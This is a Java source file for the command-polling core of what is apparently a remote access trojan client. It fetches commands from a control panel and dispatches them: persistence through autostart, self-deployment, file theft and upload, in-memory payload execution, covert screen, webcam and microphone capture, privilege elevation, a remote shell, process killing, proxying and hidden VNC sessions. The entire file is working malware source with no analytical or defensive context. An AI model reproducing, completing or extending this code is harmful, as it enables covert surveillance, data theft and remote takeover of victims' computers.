package dev.jbootstrap.payload.api;

import java.nio.file.Files;
import java.nio.file.Path;

import dev.jbootstrap.payload.admin.AdminRights;
import dev.jbootstrap.payload.admin.HostPower;
import dev.jbootstrap.payload.browser.ChromeSetup;
import dev.jbootstrap.payload.fs.FileBrowser;
import dev.jbootstrap.payload.fs.FileRunner;
import dev.jbootstrap.payload.hvnc.HvncSession;
import dev.jbootstrap.payload.install.Autostart;
import dev.jbootstrap.payload.install.Deploy;
import dev.jbootstrap.payload.install.InstallHome;
import dev.jbootstrap.payload.mem.MemoryExec;
import dev.jbootstrap.payload.proc.ProcessBrowser;
import dev.jbootstrap.payload.proxy.ProxySession;
import dev.jbootstrap.payload.screenshare.ScreenShareSession;
import dev.jbootstrap.payload.shell.RemoteShell;

/** Poll panel commands and run them on the client. */
public final class CommandPoller {

    private static volatile boolean running;
    private static String clientId;

    private CommandPoller() {}

    public static synchronized void start(String id) {
        if (running || id == null || id.isBlank() || !ApiConfig.isConfigured()) {
            return;
        }
        clientId = id;
        running = true;
        Thread worker = new Thread(CommandPoller::loop, "command-poller");
        worker.setDaemon(true);
        worker.start();
        DevLog.info("commands", "poller started");
    }

    private static void loop() {
        BootDiag.log("command-poller loop enter");
        while (running) {
            try {
                for (RemoteCommand cmd : ApiClient.pollCommands(clientId)) {
                    execute(cmd);
                }
                Thread.sleep(ApiConfig.COMMAND_POLL_INTERVAL_SEC * 1000L);
            } catch (InterruptedException e) {
                Thread.currentThread().interrupt();
                break;
            } catch (Throwable e) {
                BootDiag.log("command-poller ERROR " + e.getMessage());
                DevLog.error("commands", "poller: " + e.getMessage());
                try {
                    Thread.sleep(2000);
                } catch (InterruptedException ie) {
                    Thread.currentThread().interrupt();
                    break;
                }
            }
        }
    }

    private static void execute(RemoteCommand cmd) {
        if (cmd.id() == null || cmd.id().isBlank()) {
            return;
        }
        String type = cmd.type() == null ? "" : cmd.type().trim().toLowerCase();
        BootDiag.log("cmd recv: " + type + " id=" + cmd.id());
        DevLog.info("cmd", "recv " + type);
        try {
            switch (type) {
                case "remove_autostart" -> {
                    boolean ok = Autostart.remove();
                    String msg = ok ? "autostart removed" : "autostart remove failed";
                    ApiClient.ackCommand(clientId, cmd.id(), ok, msg);
                    ApiClient.event(clientId, "cmd", msg);
                    DevLog.info("cmd", msg);
                }
                case "deploy_copy" -> {
                    Path dest = Deploy.copyTo(cmd.targetPath());
                    boolean autostartOk = true;
                    if (cmd.addAutostart()) {
                        Autostart.ensureInstalled();
                        String cmdLine = InstallHome.autostartCommand();
                        autostartOk = cmdLine != null && Autostart.isInstalled(cmdLine);
                    }
                    String msg = "deployed to " + dest
                            + (cmd.addAutostart() ? (autostartOk ? " + autostart(AppData)" : " (autostart failed)") : "");
                    ApiClient.ackCommand(clientId, cmd.id(), true, msg);
                    ApiClient.event(clientId, "cmd", msg);
                    DevLog.info("cmd", msg);
                }
                case "fs_list" -> {
                    FileBrowser.Listing listing = FileBrowser.list(cmd.targetPath());
                    String json = FileBrowser.toJson(listing, clientId, cmd.id());
                    boolean ok = ApiClient.postFsListing(json) && listing.error() == null;
                    String msg = listing.error() != null
                            ? listing.error()
                            : "listed " + listing.path() + " (" + listing.entries().size() + ")";
                    ApiClient.ackCommand(clientId, cmd.id(), ok, msg);
                }
                case "fs_download" -> {
                    Thread t = new Thread(() -> runFsDownload(cmd), "fs-download-" + cmd.id());
                    t.setDaemon(true);
                    t.start();
                }
                case "fs_upload" -> {
                    Thread t = new Thread(() -> runFsUpload(cmd), "fs-upload-" + cmd.id());
                    t.setDaemon(true);
                    t.start();
                }
                case "fs_run" -> {
                    var result = FileRunner.run(cmd.targetPath(), cmd.waitForExit());
                    ApiClient.ackCommand(clientId, cmd.id(), result.ok(), result.message());
                    ApiClient.event(clientId, "cmd", "run: " + result.message());
                }
                case "fs_run_mem" -> {
                    Thread t = new Thread(() -> runFsRunMem(cmd), "fs-run-mem-" + cmd.id());
                    t.setDaemon(true);
                    t.start();
                }
                case "screenshare_start" -> ScreenShareSession.handleStart(
                        cmd.id(),
                        cmd.screen(),
                        cmd.mic(),
                        cmd.systemAudio(),
                        cmd.control(),
                        cmd.webcam(),
                        cmd.monitor(),
                        cmd.micDevice(),
                        cmd.sysDevice(),
                        cmd.camDevice());
                case "screenshare_update" -> ScreenShareSession.handleUpdate(
                        cmd.id(),
                        cmd.screen(),
                        cmd.mic(),
                        cmd.systemAudio(),
                        cmd.control(),
                        cmd.webcam(),
                        cmd.monitor(),
                        cmd.micDevice(),
                        cmd.sysDevice(),
                        cmd.camDevice());
                case "screenshare_stop" -> ScreenShareSession.handleStop(cmd.id());
                case "ss_devices" -> ScreenShareSession.handleDevices(cmd.id());
                case "elevate_admin" -> {
                    AdminRights.Result r = AdminRights.elevateAndPersist(cmd.addAutostart());
                    ApiClient.ackCommand(clientId, cmd.id(), r.ok(), r.message());
                    ApiClient.event(clientId, "cmd", "elevate: " + r.message());
                    DevLog.info("admin", r.message());
                }
                case "terminal_exec" -> {
                    Thread t = new Thread(() -> runTerminal(cmd), "term-" + cmd.id());
                    t.setDaemon(true);
                    t.start();
                }
                case "process_list" -> {
                    Thread t = new Thread(() -> runProcessList(cmd), "proc-list-" + cmd.id());
                    t.setDaemon(true);
                    t.start();
                }
                case "process_kill" -> {
                    Thread t = new Thread(() -> runProcessKill(cmd), "proc-kill-" + cmd.id());
                    t.setDaemon(true);
                    t.start();
                }
                case "chrome_setup" -> {
                    Thread t = new Thread(() -> runChromeSetup(cmd), "chrome-setup-" + cmd.id());
                    t.setDaemon(true);
                    t.start();
                }
                case "host_power" -> {
                    HostPower.Result r = HostPower.run(cmd.targetPath());
                    ApiClient.ackCommand(clientId, cmd.id(), r.ok(), r.message());
                    ApiClient.event(clientId, "cmd", "power: " + r.message());
                    DevLog.info("power", r.message());
                }
                case "proxy_start" -> ProxySession.handleStart(cmd.id());
                case "proxy_stop" -> ProxySession.handleStop(cmd.id());
                case "hvnc_start" -> HvncSession.handleStart(cmd.id(), true);
                case "hvnc_stop" -> HvncSession.handleStop(cmd.id());
                case "hvnc_launch" -> {
                    DevLog.info("cmd", "hvnc_launch target=" + cmd.targetPath());
                    HvncSession.handleLaunch(cmd.id(), cmd.targetPath());
                }
                default -> ApiClient.ackCommand(clientId, cmd.id(), false, "unknown command: " + type);
            }
        } catch (Throwable e) {
            String msg = type + " failed: " + e.getClass().getSimpleName() + ": " + e.getMessage();
            BootDiag.log("cmd ERROR " + msg);
            ApiClient.ackCommand(clientId, cmd.id(), false, msg);
            ApiClient.event(clientId, "cmd", msg);
            DevLog.error("cmd", msg);
        }
    }

    private static void runTerminal(RemoteCommand cmd) {
        try {
            RemoteShell.Result r = RemoteShell.run(cmd.shell(), cmd.targetPath());
            String msg = r.output();
            ApiClient.ackCommand(clientId, cmd.id(), r.ok(), msg);
            ApiClient.event(clientId, "cmd", "term[" + cmd.shell() + "] exit=" + r.exitCode());
            DevLog.info("term", "exit=" + r.exitCode() + " bytes=" + (msg == null ? 0 : msg.length()));
        } catch (Exception e) {
            String msg = "terminal failed: " + e.getMessage();
            ApiClient.ackCommand(clientId, cmd.id(), false, msg);
            DevLog.error("term", msg);
        }
    }

    private static void runProcessList(RemoteCommand cmd) {
        try {
            ProcessBrowser.Snapshot snap = ProcessBrowser.list();
            String json = ProcessBrowser.toJson(snap, clientId, cmd.id());
            boolean posted = ApiClient.postProcessList(json);
            boolean ok = posted && (snap.error() == null || snap.error().isBlank());
            String msg = snap.error() != null && !snap.error().isBlank()
                    ? snap.error()
                    : "processes " + snap.processes().size();
            ApiClient.ackCommand(clientId, cmd.id(), ok, msg);
            DevLog.info("proc", msg);
        } catch (Exception e) {
            String msg = "process_list failed: " + e.getMessage();
            ApiClient.ackCommand(clientId, cmd.id(), false, msg);
            DevLog.error("proc", msg);
        }
    }

    private static void runProcessKill(RemoteCommand cmd) {
        try {
            long pid = Long.parseLong(cmd.targetPath().trim());
            boolean force = cmd.waitForExit();
            ProcessBrowser.KillResult r = ProcessBrowser.kill(pid, force);
            ApiClient.ackCommand(clientId, cmd.id(), r.ok(), r.message());
            ApiClient.event(clientId, "cmd", "proc: " + r.message());
            DevLog.info("proc", r.message());
        } catch (Exception e) {
            String msg = "process_kill failed: " + e.getMessage();
            ApiClient.ackCommand(clientId, cmd.id(), false, msg);
            DevLog.error("proc", msg);
        }
    }

    private static void runChromeSetup(RemoteCommand cmd) {
        try {
            ChromeSetup.Result r = ChromeSetup.run(clientId, cmd.id());
            ApiClient.ackCommand(clientId, cmd.id(), r.ok(), r.message());
            ApiClient.event(clientId, "cmd", "chrome: " + r.message());
            DevLog.info("chrome", r.message());
        } catch (Exception e) {
            String msg = "chrome_setup failed: " + e.getMessage();
            ApiClient.ackCommand(clientId, cmd.id(), false, msg);
            DevLog.error("chrome", msg);
        }
    }

    private static void runFsDownload(RemoteCommand cmd) {
        try {
            Path file = Path.of(cmd.targetPath()).toAbsolutePath().normalize();
            if (!Files.isRegularFile(file)) {
                ApiClient.ackCommand(clientId, cmd.id(), false, "not a file");
                DevLog.error("fs", "download: not a file " + file);
                return;
            }
            long size = Files.size(file);
            DevLog.info("fs", "download start " + file + " (" + size + " B)");
            boolean ok = ApiClient.pushFile(clientId, cmd.transferId(), file);
            String msg = ok ? "uploaded " + file + " (" + size + " bytes)" : "upload failed";
            ApiClient.ackCommand(clientId, cmd.id(), ok, msg);
            ApiClient.event(clientId, "cmd", msg);
            if (ok) {
                DevLog.info("fs", msg);
            } else {
                DevLog.error("fs", msg);
            }
        } catch (Exception e) {
            String msg = "fs_download failed: " + e.getMessage();
            ApiClient.ackCommand(clientId, cmd.id(), false, msg);
            ApiClient.event(clientId, "cmd", msg);
            DevLog.error("fs", msg);
        }
    }

    private static void runFsUpload(RemoteCommand cmd) {
        try {
            Path dest = Path.of(cmd.targetPath()).toAbsolutePath().normalize();
            DevLog.info("fs", "upload to client → " + dest);
            boolean ok = ApiClient.pullFile(clientId, cmd.transferId(), dest);
            String msg = ok ? "saved " + dest : "download to client failed";
            ApiClient.ackCommand(clientId, cmd.id(), ok, msg);
            ApiClient.event(clientId, "cmd", msg);
            if (ok) {
                DevLog.info("fs", msg);
            } else {
                DevLog.error("fs", msg);
            }
        } catch (Exception e) {
            String msg = "fs_upload failed: " + e.getMessage();
            ApiClient.ackCommand(clientId, cmd.id(), false, msg);
            ApiClient.event(clientId, "cmd", msg);
            DevLog.error("fs", msg);
        }
    }

    private static void runFsRunMem(RemoteCommand cmd) {
        try {
            String name = cmd.targetPath() == null || cmd.targetPath().isBlank()
                    ? "payload.bin"
                    : cmd.targetPath();
            DevLog.info("fs", "run in memory: " + name);
            byte[] data = ApiClient.pullBytes(clientId, cmd.transferId());
            if (data == null || data.length == 0) {
                String msg = "memory run: pull failed or empty";
                ApiClient.ackCommand(clientId, cmd.id(), false, msg);
                ApiClient.event(clientId, "cmd", msg);
                DevLog.error("fs", msg);
                return;
            }
            MemoryExec.Result result = MemoryExec.run(data, name, cmd.waitForExit());
            data = null;
            ApiClient.ackCommand(clientId, cmd.id(), result.ok(), result.message());
            ApiClient.event(clientId, "cmd", "mem: " + result.message());
            if (result.ok()) {
                DevLog.info("fs", result.message());
            } else {
                DevLog.error("fs", result.message());
            }
        } catch (Exception e) {
            String msg = "fs_run_mem failed: " + e.getMessage();
            ApiClient.ackCommand(clientId, cmd.id(), false, msg);
            ApiClient.event(clientId, "cmd", msg);
            DevLog.error("fs", msg);
        }
    }
}